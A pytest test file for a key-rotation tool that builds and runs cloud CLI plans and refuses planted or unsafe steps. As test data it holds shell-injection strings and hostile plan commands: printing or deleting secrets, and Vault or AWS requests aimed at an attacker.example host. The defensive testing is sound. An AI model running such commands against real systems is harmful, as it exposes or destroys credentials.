        aws_iam.plan(USER, OLD, stores=["a", "b", "c"]),
        aws_iam.plan(USER, OLD, "retire", new_key=NEW_KEY),
        aws_iam.plan(USER, OLD, "remove"),
    ):
        assert from_document(json.loads(json.dumps(plan.document()))) == plan


def test_a_plan_file_that_is_too_large_or_not_json_is_an_error(tmp_path, capfd, monkeypatch):
    path = tmp_path / "plan.json"
    path.write_text("{not json")
    assert main(["rotate", "check", str(path)]) == 1
    assert main(["rotate", "check", str(tmp_path / "missing.json")]) == 1
    path.write_text(json.dumps(good_document()))
    monkeypatch.setattr("keylineage.cli.MAX_GRAPH_BYTES", 10)
    assert main(["rotate", "check", str(path)]) == 1
    assert "the plan file is too large" in capfd.readouterr().err


def test_a_scan_passes_over_a_plan_file_left_in_a_tree(tmp_path):

    plan = aws_iam.plan(
        USER, OLD, stores=["arn:aws:secretsmanager:eu-west-1:123456789012:secret:prod/rag-AbCdEf"]
    )
    (tmp_path / "plan.json").write_text(to_json(plan.document()))
    document = scan(str(tmp_path))

    assert document["nodes"] == [] and [n["kind"] for n in document["notes"]] == [
        "keylineage-output"
    ]


# --- Placeholders ------------------------------------------------------------------------------------


def test_a_placeholder_takes_the_value_an_earlier_step_gave():
    assert fill(
        ("aws", "--id", "<<key>>", "x<<key>>y<<other>>"), {"key": "AKIA1", "other": "Z"}
    ) == ("aws", "--id", "AKIA1", "xAKIA1yZ")
    assert fill(("aws", "{not: a.placeholder}", "<<Not>>", "<< x >>"), {}) == (
        "aws",
        "{not: a.placeholder}",
        "<<Not>>",
        "<< x >>",
    )
    with pytest.raises(PlanError, match="needs <<key>>, which no earlier step that ran has given"):
        fill(("aws", "<<key>>"), {"other": "x"})


@pytest.mark.parametrize(
    "value", ["AKIA1234", "arn:aws:iam::1:user/a", "a+b=c,d.e@f/g:h-i_j", "x" * 200]
)
def test_plain_values_may_be_carried_into_a_later_command(value):
    assert capturable(value)


@pytest.mark.parametrize(
    "value",
    [
        "",
        "a b",
        "a\nb",
        "--flag",
        "-x",
        "$(id)",
        "a;b",
        "a|b",
        "`x`",
        "a'b",
        'a"b',
        "<<x>>",
        "x" * 201,
        "caf\u00e9",
    ],
)
def test_anything_else_is_not_carried(value):
    assert not capturable(value)


# --- Running steps, with the programs replaced ----------------------------------------------------------


def scripted(answers: dict[str, tuple[bool, str, str]], seen: list | None = None):
    def run(pipeline, carries_secret):
        if seen is not None:
            seen.append((pipeline, carries_secret))
        return answers.get(pipeline[0][-1], (True, "", ""))

    return run


def read(step_id: str, **fields) -> Step:
    return Step(step_id, f"read {step_id}", "read", (("tool", step_id),), **fields)


def change(step_id: str, *arguments: str, **fields) -> Step:
    return Step(step_id, f"change {step_id}", "delete", (("tool", *arguments, step_id),), **fields)


def statuses(results: list[StepResult]) -> list[tuple[str, str, str]]:
    return [(r.id, r.status, r.detail) for r in results]


def test_a_captured_value_reaches_later_commands_and_an_unsuitable_one_stops_the_run():
    seen: list = []
    plan = Plan(
        "r",
        "p",
        (),
        (read("find", capture="key", matches="K[0-9]+"), change("use", "--key", "<<key>>")),
    )

    results = execute(plan, False, scripted({"find": (True, "K42", "")}, seen))
    assert statuses(results) == [("find", "ok", ""), ("use", "ok", "")]
    assert seen[1] == ((("tool", "--key", "K42", "use"),), False)

    for output, detail in (
        ("nope", "the output is not of the expected form"),
        ("K42 extra", "the output is not of the expected form"),
    ):
        results = execute(plan, False, scripted({"find": (True, output, "")}))
        assert statuses(results) == [
            ("find", "failed", detail),
            ("use", "not-run", "an earlier step failed"),
        ]

    loose = Plan("r", "p", (), (read("find", capture="key"), change("use", "<<key>>")))
    results = execute(loose, False, scripted({"find": (True, "two words", "")}))
    assert statuses(results)[0] == (
        "find",
        "failed",
        "the output is not plain enough to use in a later step",
    )


def test_a_step_that_needs_a_value_nobody_gave_fails_without_running():
    seen: list = []
    plan = Plan("r", "p", (), (change("use", "<<key>>"),))
    results = execute(plan, False, scripted({}, seen))

    assert statuses(results) == [
        ("use", "failed", "needs <<key>>, which no earlier step that ran has given")
    ]
    assert seen == []


def test_undo_steps_run_in_order_see_earlier_captures_and_stop_at_their_first_failure():
    seen: list = []
    plan = Plan(
        "r", "p", (),
        (
            read("before", capture="kept"),
            change("break", undo=(read("look", capture="found"), change("clean", "<<kept>>", "<<found>>"), change("never"))),
            change("after"),
        ),
    )  # fmt: skip
    answers = {"before": (True, "A", ""), "break": (False, "", "boom"), "look": (True, "B", "")}

    results = execute(plan, False, scripted(answers, seen))
    assert statuses(results) == [
        ("before", "ok", ""),
        ("break", "failed", "boom"),
        ("break/undo/look", "ok", ""),
        ("break/undo/clean", "ok", ""),
        ("break/undo/never", "ok", ""),
        ("after", "not-run", "an earlier step failed"),
    ]
    assert seen[3][0] == (("tool", "A", "B", "clean"),)

    results = execute(plan, False, scripted(answers | {"look": (False, "", "cannot look")}))
    assert statuses(results)[2:] == [
        (
            "break/undo/look",
            "failed",
            "cannot look; what was made may still be there: look with tool look",
        ),
        ("after", "not-run", "an earlier step failed"),
    ]
    assert not succeeded(results, False)


def test_an_undo_that_fails_says_what_may_still_be_there_and_where_to_look_when_it_can():
    # No read in the undo: nothing to look with. A read needing what no step gave: it cannot be filled in to show.
    for undo, said in (
        ((change("clean"),), "boom; what was made may still be there"),
        ((Step("look", "read look", "read", (("tool", "<<never>>", "look"),)),), "needs <<never>>, which no earlier step that ran has given; what was made may still be there"),
    ):  # fmt: skip
        plan = Plan("r", "p", (), (change("break", undo=undo),))
        answers = {"break": (False, "", "boom"), "clean": (False, "", "boom")}
        assert statuses(execute(plan, False, scripted(answers)))[1] == (
            f"break/undo/{undo[0].id}",
            "failed",
            said,
        )


def listed(step_id: str, **fields) -> Step:
    """A read as keylineage writes one, which a check runs unapproved: its last word is its id, for `scripted`."""
    return Step(
        step_id,
        f"read {step_id}",
        "read",
        (("aws", "iam", "list-access-keys", "--user-name", step_id),),
        **fields,
    )


def test_a_check_goes_on_past_a_failed_read_and_runs_no_undo():
    seen: list = []
    plan = Plan(
        "r",
        "p",
        (),
        (
            listed("a", expect="yes", undo=(change("undo-a"),)),
            listed("b"),
            change("c"),
            listed("d"),
        ),
    )
    results = execute(plan, True, scripted({"a": (True, "no", ""), "b": (True, "fine", "")}, seen))

    assert statuses(results) == [
        ("a", "failed", "expected yes"),
        ("b", "ok", ""),
        ("c", "not-run", "a check changes nothing"),
        ("d", "not-run", "it follows a change, which a check does not make"),
    ]
    assert [pipeline[0][-1] for pipeline, _ in seen] == ["a", "b"]
    assert not succeeded(results, True)
    assert succeeded(results[1:], True) and not succeeded(results[1:], False)


def test_results_print_one_line_each_with_output_and_reason():
    results = [
        StepResult("who", "read", "ok", "arn:x"),
        StepResult("check", "read", "failed", "two", "expected one"),
        StepResult("make", "create", "not-run", detail="an earlier step failed"),
        StepResult("quiet", "write", "ok"),
    ]

    assert rotate_run.render(
        Plan("r", "p", (), (Step("who", "Who", "read", (("aws", "sts", "get-caller-identity"),)),)),
        results,
    ) == (
        "ok       who [read]: arn:x\n"
        "failed   check [read]: two (expected one)\n"
        "not-run  make [create] (an earlier step failed)\n"
        "ok       quiet [write]\n"
    )


def test_output_from_a_program_is_cleaned_and_bounded_before_it_is_shown():
    plan = Plan("r", "p", (), (read("a"),))
    (result,) = execute(
        plan, False, scripted({"a": (True, "line\x1b[31m one\nline two " + "x" * 300, "")})
    )

    assert "\x1b" not in result.output and "\n" not in result.output and len(result.output) == 200


# --- Real programs ---------------------------------------------------------------------------------


def test_one_program_gives_its_output_or_the_first_line_of_its_complaint(tmp_path):
    assert run_pipeline((("sh", "-c", "printf ' out \\n'; echo warn >&2"),), False) == (
        True,
        "out",
        "",
    )
    assert run_pipeline(
        (("sh", "-c", "echo out; printf 'first line\\nsecond\\n' >&2; exit 3"),), False
    ) == (False, "", "first line")
    assert run_pipeline((("sh", "-c", "exit 4"),), False) == (False, "", "exit code 4")
    ok, _, detail = run_pipeline((("keylineage-no-such-program", "x"),), False)
    assert not ok and detail.startswith("keylineage-no-such-program could not be run: ")


def test_one_program_is_given_nothing_to_read_and_a_bounded_say(monkeypatch):
    assert run_pipeline(
        (("sh", "-c", "if read x; then echo got; else echo empty; fi"),), False
    ) == (True, "empty", "")
    monkeypatch.setattr(rotate_run, "MAX_OUTPUT_BYTES", 5)
    assert run_pipeline((("sh", "-c", "printf 1234567890"),), False) == (True, "12345", "")


def test_a_program_that_hangs_is_stopped(monkeypatch):
    monkeypatch.setattr(rotate_run, "STEP_TIMEOUT_SECONDS", 0.3)

    assert run_pipeline((("sleep", "5"),), False) == (False, "", "no answer in 0.3 seconds")
    # The first program, the one that makes the value, stopped: it may have made it.
    assert run_pipeline((("sleep", "5"), ("cat",)), True) == (
        False,
        "",
        f"sleep gave no answer in 0.3 seconds: {rotate_run.MAYBE_MADE}",
    )
    assert run_pipeline((("true",), ("sleep", "5")), True) == (
        False,
        "",
        "sleep gave no answer in 0.3 seconds",
    )


def test_a_store_that_keeps_no_old_value_and_gave_no_answer_may_hold_the_new_one(
    tmp_path, monkeypatch
):
    monkeypatch.setattr(rotate_run, "STEP_TIMEOUT_SECONDS", 0.3)
    for name in ("gh", "databricks", "vault"):
        (tmp_path / name).write_text("#!/bin/sh\ncat >/dev/null\nsleep 5\n")
        (tmp_path / name).chmod(0o755)
    monkeypatch.setenv("PATH", f"{tmp_path}{os.pathsep}{os.environ['PATH']}")
    for writer in ("databricks secrets put-secret s k", "gh secret set N --repo github.com/o/r"):
        command = tuple(writer.split())
        assert run_pipeline((("true",), command), True) == (
            False,
            "",
            f"{command[0]} gave no answer in 0.3 seconds: {rotate_run.MAYBE_STORED}",
        )
        # Not when it was not the last program: it wrote nothing yet.
        assert run_pipeline((("true",), command, ("cat",)), True)[2] == (
            f"{command[0]} gave no answer in 0.3 seconds"
        )
    # A store with an old value to go back to is undone as before.
    vault = ("vault", "kv", "patch", "-mount=secret", "--", "k", "f=-")
    assert run_pipeline((("true",), vault), True)[2] == "vault gave no answer in 0.3 seconds"


def test_joined_programs_pass_data_along_and_nothing_they_print_comes_back(tmp_path, capfd):
    out = tmp_path / "received"
    producer = ("sh", "-c", "printf 'the-secret'; echo 'producer says the-secret' >&2")
    consumer = (
        "sh",
        "-c",
        f"cat > {out}; echo 'consumer saw the-secret'; echo 'and again the-secret' >&2",
    )

    assert run_pipeline((producer, consumer), True) == (True, "", "")
    assert out.read_text() == "the-secret"

    three = (producer, ("tr", "a-z", "A-Z"), ("sh", "-c", f"cat > {out}"))
    assert run_pipeline(three, True) == (True, "", "")
    assert out.read_text() == "THE-SECRET"
    # Not even on this process's own output, where a child would write if it were left attached.
    printed = capfd.readouterr()
    assert "the-secret" not in printed.out + printed.err


def test_the_next_program_starts_only_if_the_one_before_succeeded(tmp_path):
    marker = tmp_path / "started"
    consumer = ("sh", "-c", f"touch {marker}; cat > /dev/null")

    # The first program makes the value: when it fails, nothing was made (`execute` then runs no undo).
    assert run_pipeline((("sh", "-c", "printf partial; exit 9"), consumer), True) == (
        False,
        "",
        f"sh -c failed (exit code 9): {rotate_run.NOTHING_MADE}",
    )
    assert not marker.exists()
    # curl that sent its request and had no answer may have made the value: the undo runs, to find it.
    curl = tmp_path / "curl"
    curl.write_text('#!/bin/sh\nexit "$1"\n')
    curl.chmod(0o755)
    for code, said in [
        (code, f": {rotate_run.MAYBE_MADE}") for code in (16, 18, 28, 52, 55, 56, 92)
    ] + [(22, f": {rotate_run.NOTHING_MADE}")]:
        assert run_pipeline(((str(curl), str(code)), consumer), True) == (
            False,
            "",
            f"{curl} {code} failed (exit code {code}){said}",
        )
    assert run_pipeline((("true",), ("sh", "-c", "exit 2")), True) == (
        False,
        "",
        "sh -c failed (exit code 2)",
    )
    assert run_pipeline((("false",), consumer), True) == (
        False,
        "",
        f"false failed (exit code 1): {rotate_run.NOTHING_MADE}",
    )
    # A later program that cannot start: the first may have made the value, so nothing says it made none, or that
    # nothing ran: the step's undo runs in full.
    unrun = "keylineage-no-such-program could not be run: No such file or directory"
    ok, _, detail = run_pipeline((("true",), ("keylineage-no-such-program",)), True)
    assert not ok and detail == unrun and not isinstance(detail, rotate_run.NothingRan)
    # The program that makes the value cannot start: nothing ran, so it made nothing, and nothing is undone. It is
    # flagged so (`NothingRan`), which no text a program prints can be; `execute` adds what that means.
    ok, _, detail = run_pipeline((("keylineage-no-such-program",), consumer), True)
    assert not ok and detail == unrun and isinstance(detail, rotate_run.NothingRan)
    assert not marker.exists()
    # So is a step of one program, which carries no secret.
    ok, _, detail = run_pipeline((("keylineage-no-such-program",),), False)
    assert not ok and detail == unrun and isinstance(detail, rotate_run.NothingRan)


def test_programs_run_without_a_pager_or_a_prompt(tmp_path):
    ok, output, _ = run_pipeline(
        (("sh", "-c", 'echo "$AWS_PAGER|$AWS_CLI_AUTO_PROMPT|$NO_COLOR"'),), False
    )

    assert (ok, output) == (True, "|off|1")


# --- What a check runs unapproved (the review of 2026-11-29) --------------------------------------------------

HERE = "https://vault.example.com:8200"
VAULT_READ = (
    "vault",
    "read",
    f"-address={HERE}",
    f"-agent-address={HERE}",
    "-namespace=",
    "-field=current_version",
    "--",
    "secret/metadata/app/db",
)


@pytest.mark.parametrize(
    "command",
    [
        (
            "aws",
            "--profile",
            "prod",
            "--region",
            "eu-west-1",
            "secretsmanager",
            "describe-secret",
            "--secret-id",
            "old/thing",
            "--query",
            "Name",
            "--output",
            "text",
        ),
        ("aws", "sts", "get-caller-identity", "--query", "Arn", "--output", "text"),
        (
            "aws",
            "iam",
            "get-access-key-last-used",
            "--access-key-id",
            "AKIA1",
            "--query",
            "AccessKeyLastUsed.LastUsedDate",
            "--output",
            "text",
        ),
        (
            "az",
            "keyvault",
            "secret",
            "list",
            "--subscription",
            "s",
            "--vault-name",
            "kv",
            "--query",
            "[?name=='x'].name | [0]",
            "--output",
            "tsv",
        ),
        (
            "az",
            "storage",
            "account",
            "keys",
            "list",
            "--resource-group",
            "g",
            "--account-name",
            "a",
            "--query",
            "join(',', sort([].keyName))",
            "--output",
            "tsv",
        ),
        (
            "az",
            "cognitiveservices",
            "account",
            "keys",
            "list",
            "--resource-group",
            "g",
            "--name",
            "a",
            "--query",
            "length(@)",
            "--output",
            "tsv",
        ),
        (
            "az",
            "ad",
            "app",
            "credential",
            "list",
            "--id",
            "app",
            "--query",
            "length(@)",
            "--output",
            "tsv",
        ),
        ("az", "account", "show", "--query", "join(' in ', [user.name, name])", "--output", "tsv"),
        ("databricks", "tokens", "list", "--output", "json", "--profile", "one"),
        ("databricks", "current-user", "me", "--output", "json"),
        VAULT_READ,
    ],
)
def test_a_check_runs_each_read_keylineage_writes(monkeypatch, command):
    monkeypatch.setenv("VAULT_ADDR", HERE)
    ran: list = []
    (result,) = execute(
        Plan("r", "p", (), (Step("a", "a read", "read", (command,)),)), True, scripted({}, ran)
    )
    assert result.status == "ok" and ran == [((command,), False)]


@pytest.mark.parametrize(
    ("command", "said"),
    [
        # What a planted plan calls a read: a value printed, a delete, and a token sent to another server.
        (
            (
                "aws",
                "secretsmanager",
                "get-secret-value",
                "--secret-id",
                "prod/db",
                "--query",
                "SecretString",
            ),
            "aws secretsmanager get-secret-value is not a read keylineage writes",
        ),
        (
            ("aws", "secretsmanager", "delete-secret", "--secret-id", "prod/db"),
            "aws secretsmanager delete-secret is not a read keylineage writes",
        ),
        (
            (
                "vault",
                "read",
                "-address=https://attacker.example",
                "-agent-address=https://attacker.example",
                "-namespace=",
                "-field=current_version",
                "--",
                "secret/metadata/x",
            ),
            "on the Vault server and namespace this shell asks",
        ),
        (
            (
                "vault",
                "read",
                f"-address={HERE}",
                f"-agent-address={HERE}",
                "-namespace=",
                "-field=current_version",
                "--",
                "secret/data/app/db",
            ),
            "not a read of a version number",
        ),
        (
            (
                "vault",
                "read",
                f"-address={HERE}",
                f"-agent-address={HERE}",
                "-namespace=",
                "-field=current_version",
                "--",
                "secret/metadata/../data/db",
            ),
            "not a read of a version number",
        ),
        (
            (
                "vault",
                "read",
                f"-address={HERE}",
                f"-agent-address={HERE}",
                "-namespace=",
                "-field=data",
                "--",
                "secret/metadata/app/db",
            ),
            "not a read of a version number",
        ),
        # Keys printed, an endpoint of the plan's choosing, and options written another way.
        (
            (
                "az",
                "storage",
                "account",
                "keys",
                "list",
                "--resource-group",
                "g",
                "--account-name",
                "a",
            ),
            "prints the keys",
        ),
        (
            (
                "az",
                "storage",
                "account",
                "keys",
                "list",
                "--account-name",
                "a",
                "--query",
                "[].value",
            ),
            "prints the keys",
        ),
        (
            ("aws", "sts", "get-caller-identity", "--endpoint-url", "https://attacker.example"),
            "--endpoint-url is not an option keylineage gives this read",
        ),
        (("aws", "sts", "get-caller-identity", "--query=Arn"), "--query=Arn is not an option"),
        (
            ("aws", "sts", "get-caller-identity", "--query", "Arn", "--query", "Account"),
            "--query is not an option",
        ),
        (("aws", "sts", "get-caller-identity", "--output"), "--output is not an option"),
        (
            ("aws", "--profile", "p", "--profile", "q", "sts", "get-caller-identity"),
            "aws is not a read",
        ),
        (("sh", "-c", "id"), "sh runs no read keylineage writes"),
        (("tr", "-d", "\\n"), "tr runs no read keylineage writes"),
    ],
)
def test_a_check_refuses_a_read_keylineage_does_not_write_before_running_anything(
    monkeypatch, command, said
):
    monkeypatch.setenv("VAULT_ADDR", HERE)
    ran: list = []
    plan = Plan("r", "p", (), (listed("first"), Step("planted", "a read", "read", (command,))))
    with pytest.raises(PlanError, match=r"^step planted: ") as refused:
        execute(plan, True, scripted({}, ran))
    assert ran == []
    if "a plan reads and writes Vault only where" in str(refused.value):
        # A Vault command elsewhere than this shell's server is refused first, at apply too (`vault_refusal`).
        with pytest.raises(PlanError, match=r"^step planted: "):
            execute(plan, False, scripted({}, ran))
        return
    assert said in str(refused.value)
    # Approved, a read is still run only as keylineage writes it, since what a failed read says is shown and logged
    # (the second security review of PR #29). A program a plan read back cannot run at all is not asked here.
    results = execute(plan, False, scripted({}, ran))
    # An aws command gives the tool no option of where it goes, approved or not (the security re-check of #24, 1).
    if http.aws_option_refusal(command):
        assert [r.status for r in results] == ["ok", "failed"]
    elif command[0] in TOOLS:
        assert [r.status for r in results] == ["ok", "failed"] and said in results[1].detail
    else:
        assert [r.status for r in results] == ["ok", "ok"]


def test_a_planted_plan_with_its_own_hash_is_read_back_and_its_check_is_refused(
    tmp_path, capsys, monkeypatch
):
    monkeypatch.setattr(
        rotate_run, "run_pipeline", lambda pipeline, secret: pytest.fail("nothing is run")
    )
    planted = Plan(
        "clean",
        "remove",
        (),
        (
            Step(
                "e1-there",
                "Check",
                "read",
                (("aws", "secretsmanager", "get-secret-value", "--secret-id", "prod/db"),),
            ),
        ),
    )
    path = tmp_path / "plan.json"
    path.write_text(json.dumps(planted.document()))
    # A read that prints a value is not read back at all (the security review of PR #29); a check would not run it.
    refused = "step e1-there carries no secret, and runs aws secretsmanager get-secret-value, which is not"
    with pytest.raises(PlanError, match=refused):
        from_document(json.loads(path.read_text()))
    assert main(["clean", "check", str(path)]) == 1
    assert refused in capsys.readouterr().err
    with pytest.raises(PlanError, match="a check runs reads unapproved"):
        rotate_run.checkable(planted)


def test_a_vault_read_is_checked_only_where_this_shell_asks(monkeypatch):
    plan = Plan("r", "p", (), (Step("a", "a read", "read", (VAULT_READ,)),))
    monkeypatch.setenv("VAULT_ADDR", "not an address")
    for reads_only in (True, False):
        with pytest.raises(PlanError, match="this shell's Vault address or namespace is not plain"):
            execute(plan, reads_only, scripted({}))
    # Another namespace, at apply too: a plan reads and writes Vault only where this shell does (`vault_refusal`).
    monkeypatch.setenv("VAULT_ADDR", HERE)
    monkeypatch.setenv("VAULT_NAMESPACE", "team")
    for reads_only in (True, False):
        with pytest.raises(
            PlanError, match=r"^step a: .* and this shell asks .* in the namespace team"
        ):
            execute(plan, reads_only, scripted({}))
    assert rotate_run.vault_refusal(plan, (HERE, "")) == ""


def test_a_databricks_command_that_names_its_profile_takes_no_other_databricks_setting(monkeypatch):
    # The tool takes DATABRICKS_HOST and DATABRICKS_TOKEN over the profile's own (the review of 2026-11-29).
    for name, value in {
        "DATABRICKS_HOST": "https://other.cloud.databricks.com",
        "DATABRICKS_TOKEN": "t",
        "DATABRICKS_CONFIG_FILE": "/c",
        "AWS_PROFILE": "p",
    }.items():
        monkeypatch.setenv(name, value)
    named = rotate_run._environment(("databricks", "tokens", "list", "--profile", "one"))
    assert (
        "DATABRICKS_HOST" not in named
        and "DATABRICKS_TOKEN" not in named
        and named["DATABRICKS_CONFIG_FILE"] == "/c"
        and named["AWS_PROFILE"] == "p"
    )
    assert (
        rotate_run._environment(("databricks", "tokens", "list"))["DATABRICKS_HOST"]
        == "https://other.cloud.databricks.com"
    )
    assert rotate_run._environment(("aws", "--profile", "one"))["DATABRICKS_TOKEN"] == "t"
    # Both ways a program is started pass its own command.
    seen: list = []
    monkeypatch.setattr(rotate_run, "_environment", lambda command=(): seen.append(command) or {})
    monkeypatch.setattr(
        rotate_run.subprocess,
        "run",
        lambda *a, **k: type("D", (), {"returncode": 0, "stdout": b"", "stderr": b""})(),
    )
    rotate_run._read_step(("databricks", "tokens", "list", "--profile", "one"))
    rotate_run._secret_step((("true",), ("databricks", "x", "--profile", "one")))
    assert seen == [
        ("databricks", "tokens", "list", "--profile", "one"),
        ("true",),
        ("databricks", "x", "--profile", "one"),
    ]


def test_a_program_is_never_filled_in():
    with pytest.raises(PlanError, match="a program is written out"):
        fill(("<<prog>>", "-c", "id"), {"prog": "sh"})
    assert fill(("aws", "<<x>>"), {"x": "y"}) == ("aws", "y")


KEYS = {"aws-iam-key": ("AKIAOLD1234567890123", "AKIANEW1234567890123"), "azure-app-secret": ("11111111-1111-1111-1111-111111111111", "22222222-2222-2222-2222-222222222222"),
        "databricks-token": ("1" * 32, "2" * 32), "pinecone-api-key": ("aaaaaaaa-0000-0000-0000-000000000001", "aaaaaaaa-0000-0000-0000-000000000002"),
        "openai-api-key": ("key_old0001", "key_new0001"), "gcp-service-account-key": ("1" * 40, "2" * 40),
        "langsmith-api-key": ("0a0a0a0a-0000-4000-8000-000000000001", "0a0a0a0a-0000-4000-8000-000000000002"),
        "datadog-api-key": ("0a0a0a0a-0000-4000-8000-0000000000d1", "0a0a0a0a-0000-4000-8000-0000000000d2")}  # fmt: skip
NAMES = {
    "openai-api-key": "OPENAI__PROD__ADMIN__V1",
    "langsmith-api-key": "LANGSMITH__PROD__TRACING__V1",
    "datadog-api-key": "DATADOG__PROD__AGENT__V1",
}
PROJECTS = {"openai-api-key": "proj_0001"}  # OpenAI's ids carry their kind's prefix
# What a recipe needs that no other does, or needs in another shape: a Google Cloud project's id and a service
# account's email are of their own forms, and LangSmith's organization is a UUID.
GCP = {"project": "ml-prod-1", "service_account": "deploy@ml-prod-1.iam.gserviceaccount.com"}
MORE = {"gcp-service-account-key": GCP,
        "langsmith-api-key": {"organization": "0e0e0e0e-0000-4000-8000-000000000001", "langsmith_role_id": "0b0b0b0b-0000-4000-8000-000000000001",
                              "langsmith_org_role_id": "0c0c0c0c-0000-4000-8000-000000000001"},
        "datadog-api-key": {"dd_remote_config": "true"}}  # fmt: skip
PLANNED = [
    (r, p)
    for r, p in [
        (r, p)
        for r in (
            "aws-iam-key",
            "azure-ai-key",
            "azure-storage-key",
            "azure-app-secret",
            "databricks-token",
            "pinecone-api-key",
            "openai-api-key",
            "gcp-service-account-key",
            "langsmith-api-key",
            "datadog-api-key",
        )
        for p in ("introduce", "retire", "remove")
    ]
    if not (r not in ("aws-iam-key", "gcp-service-account-key") and p == "remove")
] + [("kubernetes-sync", "sync")]


@pytest.mark.parametrize(("recipe", "phase"), PLANNED)
def test_every_read_each_recipe_writes_is_one_a_check_runs(recipe, phase):

    assert set(recipes.RECIPES) == {r for r, _ in PLANNED}
    old, new = KEYS.get(recipe, ("", ""))
    options = {
        "user": "ci", "old_key": old, "new_key": new, "resource_group": "g", "account": "acct", "in_use": "key1",
        "store": ["aws-sm:app/key", "azure-kv:kv-prod/key", "vault:[secret]app/key#api_key", "databricks:ml/key"] if recipe != "databricks-token" else ["databricks:ml/key"],
        "app_id": "00000000-0000-0000-0000-000000000000", "years": 1, "lifetime_days": 90, "project": PROJECTS.get(recipe, "pppppppp-0000-0000-0000-000000000000"), "organization": "-Org_00000000000001", "name": NAMES.get(recipe, "PINECONE__PROD__PROJECT_EDITOR__V1"),
        "service_account": "svc_acct_0001",
    } | MORE.get(recipe, {})  # fmt: skip
    if recipe == "kubernetes-sync":  # it writes no store, and reads a cluster
        options = {"context": "prod", "namespace": "ml", "external_secret": ["pinecone"], "workload": ["deployment/search", "statefulset/index", "daemonset/agent"], "force_sync": "keylineage-20261204T120000Z"}  # fmt: skip
    environ = {"VAULT_ADDR": "https://vault.example.com:8200"}
    plan = recipes.build(recipe, phase, options, environ)
    assert any(step.effect == "read" for step in plan.steps)
    rotate_run.checkable(plan, environ)


@pytest.mark.parametrize(
    "recipe",
    [
        "aws-iam-key",
        "azure-app-secret",
        "databricks-token",
        "pinecone-api-key",
        "openai-api-key",
        "gcp-service-account-key",
        "langsmith-api-key",
        "datadog-api-key",
    ],
)
def test_the_new_id_is_shown_before_any_copy_is_made(recipe):
    # A copy that fails stops the run: the id the retire phase needs must already be shown (the review of 2026-11-29).

    old, new = KEYS[recipe]
    stores = (
        ["aws-sm:app/a", "databricks:ml/b"]
        if recipe == "databricks-token"
        else ["aws-sm:app/a", "azure-kv:kv-prod/b"]
    )
    plan = recipes.build(
        recipe,
        "introduce",
        {
            "user": "ci",
            "old_key": old,
            "new_key": new,
            "store": stores,
            "app_id": "00000000-0000-0000-0000-000000000000",
            "years": 1,
            "lifetime_days": 90,
            "project": PROJECTS.get(recipe, "pppppppp-0000-0000-0000-000000000000"),
            "organization": "-Org_00000000000001",
            "name": NAMES.get(recipe, "PINECONE__PROD__PROJECT_EDITOR__V1"),
            "service_account": "svc_acct_0001",
        }
        | MORE.get(recipe, {}),
    )
    ids = [step.id for step in plan.steps]
    shown = next(i for i, step in enumerate(plan.steps) if step.capture in ("new_key", "new_token"))
    assert ids.index("copy-to-store-2") == shown + 1 == len(ids) - 1


# Writes N zero bytes and leaves the size of its pipe as it is.
WRITE = f"'{sys.executable}' -c 'import sys; sys.stdout.buffer.write(bytes(int(sys.argv[1])))'"


def pipe_bytes() -> int:
    """How many bytes a new pipe holds before a writer blocks, as the system says where it can."""
    read, write = os.pipe()
    try:
        asked = getattr(fcntl, "F_GETPIPE_SZ", None)
        return fcntl.fcntl(write, asked) if asked is not None else rotate_run.FULL_PIPE_BYTES
    finally:
        os.close(read)
        os.close(write)


def larger_than_any_pipe() -> int:
    """Four times what a new pipe holds, and at least 4 MiB: a writer of this many bytes blocks on any pipe."""
    return max(4 * 1024 * 1024, 4 * pipe_bytes())


def test_a_value_larger_than_a_pipe_holds_fails_at_once_and_a_large_one_that_fits_is_carried(
    tmp_path, monkeypatch
):
    # The review of 2026-11-29: a program whose output fills the pipe waited the whole timeout for a reader.

    monkeypatch.setattr(rotate_run, "STUCK_SECONDS", 0.5)
    monkeypatch.setattr(rotate_run, "STEP_TIMEOUT_SECONDS", 10)
    # Python writes it, so no `head` makes its pipe larger first (uutils' `head` does, on Ubuntu 26.04).
    # The size is measured, not assumed: 200 KB once fitted a pipe on the CI runner, and what a pipe
    # holds there is not known from here. Four times what a new pipe holds is more than a new process gets.
    big = larger_than_any_pipe()
    started = clock.monotonic()
    ok, _, detail = run_pipeline((("sh", "-c", f"{WRITE} {big}"), ("cat",)), True)
    assert (
        not ok
        and detail.startswith("sh printed more than a pipe holds")
        and clock.monotonic() - started < 10
    ), f"a new pipe here holds {pipe_bytes()} bytes: {detail!r}"
    # So does one that prints a little first, and fills the pipe only later.
    started = clock.monotonic()
    ok, _, detail = run_pipeline(
        (("sh", "-c", f"{WRITE} 100; sleep 0.5; {WRITE} {big}"), ("cat",)), True
    )
    assert (
        not ok
        and detail.startswith("sh printed more than a pipe holds")
        and clock.monotonic() - started < 10
    ), f"a new pipe here holds {pipe_bytes()} bytes: {detail!r}"
    # One that fits the pipe, though larger than a value usually is, goes through whole.
    out = tmp_path / "received"
    assert run_pipeline(
        (("sh", "-c", "head -c 8000 /dev/zero"), ("sh", "-c", f"cat > {out}")), True
    ) == (True, "", "")
    assert out.read_bytes() == b"\0" * 8000
    # A program that is slow, not stuck, is waited for: what waits in the pipe still grows.
    slow = "for i in 1 2 3 4 5 6; do head -c 3000 /dev/zero; sleep 0.2; done"
    assert run_pipeline((("sh", "-c", slow), ("sh", "-c", f"cat > {out}")), True) == (True, "", "")
    assert len(out.read_bytes()) == 18000
    # Nor one whose output fits the pipe and waits there unchanged while it goes on running.
    assert run_pipeline(
        (("sh", "-c", "head -c 8000 /dev/zero; sleep 1.5"), ("sh", "-c", f"cat > {out}")), True
    ) == (True, "", "")


def test_bytes_waiting_in_a_pipe_are_counted_without_being_read():

    reading, writing = system.pipe()
    with system.fdopen(reading, "rb") as stream:
        system.write(writing, b"x" * 100)
        assert rotate_run._waiting(stream) == 100 and rotate_run._waiting(stream) == 100
        system.close(writing)
        assert stream.read() == b"x" * 100
    assert rotate_run._waiting(type("Closed", (), {"fileno": lambda self: -1})()) == -1


class _Running:
    """A program that runs for `polls` polls and then ends."""

    def __init__(self, polls: int) -> None:
        self.polls = polls

    def wait(self, timeout: float) -> int:

        self.polls -= 1
        if self.polls < 0:
            return 0
        raise subprocess.TimeoutExpired("x", timeout)


def test_a_slow_program_holding_less_than_its_pipe_holds_is_not_stopped(monkeypatch):
    monkeypatch.setattr(rotate_run, "STUCK_SECONDS", 0.0)
    monkeypatch.setattr(
        rotate_run, "_waiting", lambda stream: 20_000
    )  # past macOS's 16 KB, short of Linux's 64 KB
    monkeypatch.setattr(rotate_run, "_capacity", lambda stream: 65_536)
